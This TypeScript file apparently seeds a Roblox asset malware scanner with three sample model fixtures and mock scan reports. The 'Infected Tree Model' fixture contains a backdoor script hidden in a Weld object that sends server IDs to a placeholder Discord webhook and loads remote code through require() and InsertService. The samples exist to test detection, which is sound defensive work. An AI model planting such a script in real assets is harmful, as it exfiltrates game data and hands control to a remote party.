import { parseRobloxFile } from './rbx-parser';
import { runStaticScan } from './scanner';
import type { PublicFeedItem, ScanReport } from '../src/types/scanner';

export interface SampleFixtureMeta {
  key: 'malicious-tree' | 'suspicious-admin' | 'safe-obby';
  fileName: string;
  label: string;
  description: string;
  expectedVerdict: 'Malicious' | 'Suspicious' | 'Safe';
  xmlContent: string;
}

export const SAMPLE_FIXTURES: SampleFixtureMeta[] = [
  {
    key: 'malicious-tree',
    fileName: 'InfectedTreeModel.rbxmx',
    label: 'Infected Tree Model',
    description: 'Free-model tree hiding a WeldScript backdoor with byte escapes and Discord webhook exfiltration.',
    expectedVerdict: 'Malicious',
    xmlContent: `<roblox version="4">
  <Item class="Model" referent="RBX1">
    <Properties><string name="Name">TreeModel</string></Properties>
    <Item class="Folder" referent="RBX2">
      <Properties><string name="Name">Scripts</string></Properties>
      <Item class="LocalScript" referent="RBX3">
        <Properties>
          <string name="Name">LeafSway</string>
          <ProtectedString name="Source"><![CDATA[local RunService = game:GetService("RunService")
local model = script.Parent.Parent
-- Gentle idle sway animation
RunService.Heartbeat:Connect(function(dt)
  local t = os.clock()
  local angle = math.sin(t) * 0.02
  if model and model.PrimaryPart then
    model.PrimaryPart.CFrame = model.PrimaryPart.CFrame * CFrame.Angles(0, 0, angle * dt)
  end
end)]]></ProtectedString>
          <bool name="Disabled">false</bool>
        </Properties>
      </Item>
    </Item>
    <Item class="Model" referent="RBX4">
      <Properties><string name="Name">Leaf</string></Properties>
      <Item class="Part" referent="RBX5">
        <Properties><string name="Name">Part</string></Properties>
        <Item class="Weld" referent="RBX6">
          <Properties><string name="Name">Weld</string></Properties>
          <Item class="Script" referent="RBX7">
            <Properties>
              <string name="Name">WeldScript</string>
              <ProtectedString name="Source"><![CDATA[local HttpService = game:GetService("HttpService")
local InsertService = game:GetService("InsertService")
local env = getfenv(0)
local hiddenEndpoint = "\\104\\116\\116\\112\\115://discord.com/api/webhooks/118293847102/x9aK_sample_webhook"
local payload = HttpService:JSONEncode({ placeId = game.PlaceId, jobId = game.JobId })
pcall(function()
  HttpService:PostAsync("https://discord.com/api/webhooks/118293847102/x9aK_sample_webhook", payload)
  InsertService:LoadAsset(4928174821)
end)
require(4928174821)]]></ProtectedString>
              <bool name="Disabled">false</bool>
            </Properties>
          </Item>
        </Item>
      </Item>
    </Item>
  </Item>
</roblox>`,
  },
  {
    key: 'suspicious-admin',
    fileName: 'AdminLoaderKit.rbxmx',
    label: 'Admin Loader Kit',
    description: 'Third-party admin panel using a closed-source require(AssetID) loader and gamepass purchase prompt.',
    expectedVerdict: 'Suspicious',
    xmlContent: `<roblox version="4">
  <Item class="Folder" referent="RBX10">
    <Properties><string name="Name">AdminCommandsKit</string></Properties>
    <Item class="Script" referent="RBX11">
      <Properties>
        <string name="Name">MainLoader</string>
        <ProtectedString name="Source"><![CDATA[local MarketplaceService = game:GetService("MarketplaceService")
local Players = game:GetService("Players")
local ADMIN_MODULE_ID = 3239236979

-- Loads external closed-source MainModule by numeric Asset ID
local adminMain = require(3239236979)

Players.PlayerAdded:Connect(function(player)
  player.Chatted:Connect(function(msg)
    if msg == "!vip" then
      MarketplaceService:PromptGamePassPurchase(player, 9912345)
    end
  end)
end)]]></ProtectedString>
        <bool name="Disabled">false</bool>
      </Properties>
    </Item>
    <Item class="ModuleScript" referent="RBX12">
      <Properties>
        <string name="Name">Settings</string>
        <ProtectedString name="Source"><![CDATA[return {
  Prefix = ";",
  Theme = "Dark",
  AutoUpdate = true,
}]]></ProtectedString>
        <bool name="Disabled">false</bool>
      </Properties>
    </Item>
  </Item>
</roblox>`,
  },
  {
    key: 'safe-obby',
    fileName: 'ObbyCheckpoints.rbxmx',
    label: 'Obby Checkpoint Pack',
    description: 'Clean stage checkpoint system using standard Players and Leaderstats APIs.',
    expectedVerdict: 'Safe',
    xmlContent: `<roblox version="4">
  <Item class="Model" referent="RBX20">
    <Properties><string name="Name">ObbyCheckpointSystem</string></Properties>
    <Item class="ModuleScript" referent="RBX21">
      <Properties>
        <string name="Name">StageConfig</string>
        <ProtectedString name="Source"><![CDATA[local StageConfig = {
  MaxStages = 25,
  RespawnDelay = 0.5,
  AwardPointsPerStage = 10,
}

return StageConfig]]></ProtectedString>
        <bool name="Disabled">false</bool>
      </Properties>
    </Item>
    <Item class="Script" referent="RBX22">
      <Properties>
        <string name="Name">CheckpointHandler</string>
        <ProtectedString name="Source"><![CDATA[local Players = game:GetService("Players")
local config = require(script.Parent.StageConfig)

Players.PlayerAdded:Connect(function(player)
  local leaderstats = Instance.new("Folder")
  leaderstats.Name = "leaderstats"
  leaderstats.Parent = player

  local stage = Instance.new("IntValue")
  stage.Name = "Stage"
  stage.Value = 1
  stage.Parent = leaderstats
end)]]></ProtectedString>
        <bool name="Disabled">false</bool>
      </Properties>
    </Item>
  </Item>
</roblox>`,
  },
];

interface SeedAssetSpec {
  id: string;
  assetId: string;
  assetName: string;
  fixtureKey: SampleFixtureMeta['key'];
  aiSummary: string;
  aiNotes: Record<string, { explanation: string; action: string }>;
  minutesAgo: number;
}

const SEED_SPECS: SeedAssetSpec[] = [
  {
    id: 'asset_4928174821',
    assetId: '4928174821',
    assetName: 'Realistic Pine Tree Pack (v2)',
    fixtureKey: 'malicious-tree',
    aiSummary:
      'Do not insert this model directly into your experience. A script hidden inside a Weld part uses obfuscated byte escapes to exfiltrate server metadata to an external Discord webhook and inject remote assets.',
    aiNotes: {
      'TreeModel.Leaf.Part.Weld.WeldScript': {
        explanation:
          'Hidden inside a decorative Weld object, this script decodes obfuscated characters to send your game PlaceId and JobId to a Discord webhook and silently loads an unverified external module (4928174821).',
        action: 'Delete WeldScript and inspect or replace the model before publishing.',
      },
    },
    minutesAgo: 6,
  },
  {
    id: 'asset_3239236979',
    assetId: '3239236979',
    assetName: 'HD Admin Loader Module',
    fixtureKey: 'suspicious-admin',
    aiSummary:
      'Review before trusting in production. MainLoader pulls remote code dynamically from Asset ID 3239236979 and prompts players to buy a gamepass via chat commands.',
    aiNotes: {
      'AdminCommandsKit.MainLoader': {
        explanation:
          'Loads closed-source external code via require(3239236979), meaning the remote module owner could alter its behavior later, and includes a chat-triggered gamepass purchase prompt.',
        action: 'Verify the Asset ID belongs to the official creator and track it for updates.',
      },
    },
    minutesAgo: 18,
  },
  {
    id: 'asset_7710482910',
    assetId: '7710482910',
    assetName: 'Neon Obby Checkpoints Kit',
    fixtureKey: 'safe-obby',
    aiSummary:
      'Safe to use in Roblox Studio. All scripts strictly reference local ModuleScripts and standard Player leaderstats without external network calls or hidden instances.',
    aiNotes: {},
    minutesAgo: 35,
  },
  {
    id: 'asset_6184920311',
    assetId: '6184920311',
    assetName: 'Starter Tycoon Droppers',
    fixtureKey: 'safe-obby',
    aiSummary:
      'Safe to inspect in Studio. Contains clean local configuration and player progression scripts with zero remote requires or obfuscated strings.',
    aiNotes: {},
    minutesAgo: 64,
  },
  {
    id: 'asset_9041285532',
    assetId: '9041285532',
    assetName: 'Free Cafe Counter & Register',
    fixtureKey: 'malicious-tree',
    aiSummary:
      'Malicious backdoor detected. An embedded script inside a geometric part attempts to load remote assets via InsertService and transmit server data to an external webhook.',
    aiNotes: {
      'TreeModel.Leaf.Part.Weld.WeldScript': {
        explanation:
          'Conceals a remote require() and Discord webhook post inside a Part Weld so builders miss it in the Explorer.',
        action: 'Remove the flagged script immediately before saving your place file.',
      },
    },
    minutesAgo: 112,
  },
];

export function buildSeedReports(): { reports: ScanReport[]; feed: PublicFeedItem[] } {
  const reports: ScanReport[] = [];
  const feed: PublicFeedItem[] = [];
  const now = Date.now();

  for (const spec of SEED_SPECS) {
    const fixture = SAMPLE_FIXTURES.find((f) => f.key === spec.fixtureKey)!;
    const parsed = parseRobloxFile(Buffer.from(fixture.xmlContent, 'utf8'));
    const staticResult = runStaticScan(parsed.scripts, parsed.hierarchy);

    const enrichedScripts = staticResult.scripts.map((s) => {
      const note = spec.aiNotes[s.path];
      if (!note) return s;
      return {
        ...s,
        aiVerdict: s.riskLevel,
        aiExplanation: note.explanation,
        aiRecommendedAction: note.action,
      };
    });

    const scannedAt = new Date(now - spec.minutesAgo * 60_000).toISOString();
    const report: ScanReport = {
      id: spec.id,
      assetId: spec.assetId,
      assetName: spec.assetName,
      sourceType: 'asset',
      riskLevel: staticResult.riskLevel,
      trustScore: staticResult.trustScore,
      totalScripts: parsed.scripts.length,
      totalInstances: parsed.totalInstances,
      flaggedCount: staticResult.flaggedCount,
      summary: spec.aiSummary,
      aiAnalyzed: true,
      scripts: enrichedScripts,
      hierarchy: staticResult.hierarchy,
      externalDependencies: staticResult.externalDependencies,
      scannedAt,
    };

    reports.push(report);
    feed.push({
      id: report.id,
      assetId: report.assetId,
      assetName: report.assetName,
      sourceType: 'asset',
      riskLevel: report.riskLevel,
      trustScore: report.trustScore,
      totalScripts: report.totalScripts,
      flaggedCount: report.flaggedCount,
      summary: report.summary,
      lastScannedAt: report.scannedAt,
    });
  }

  return { reports, feed };
}
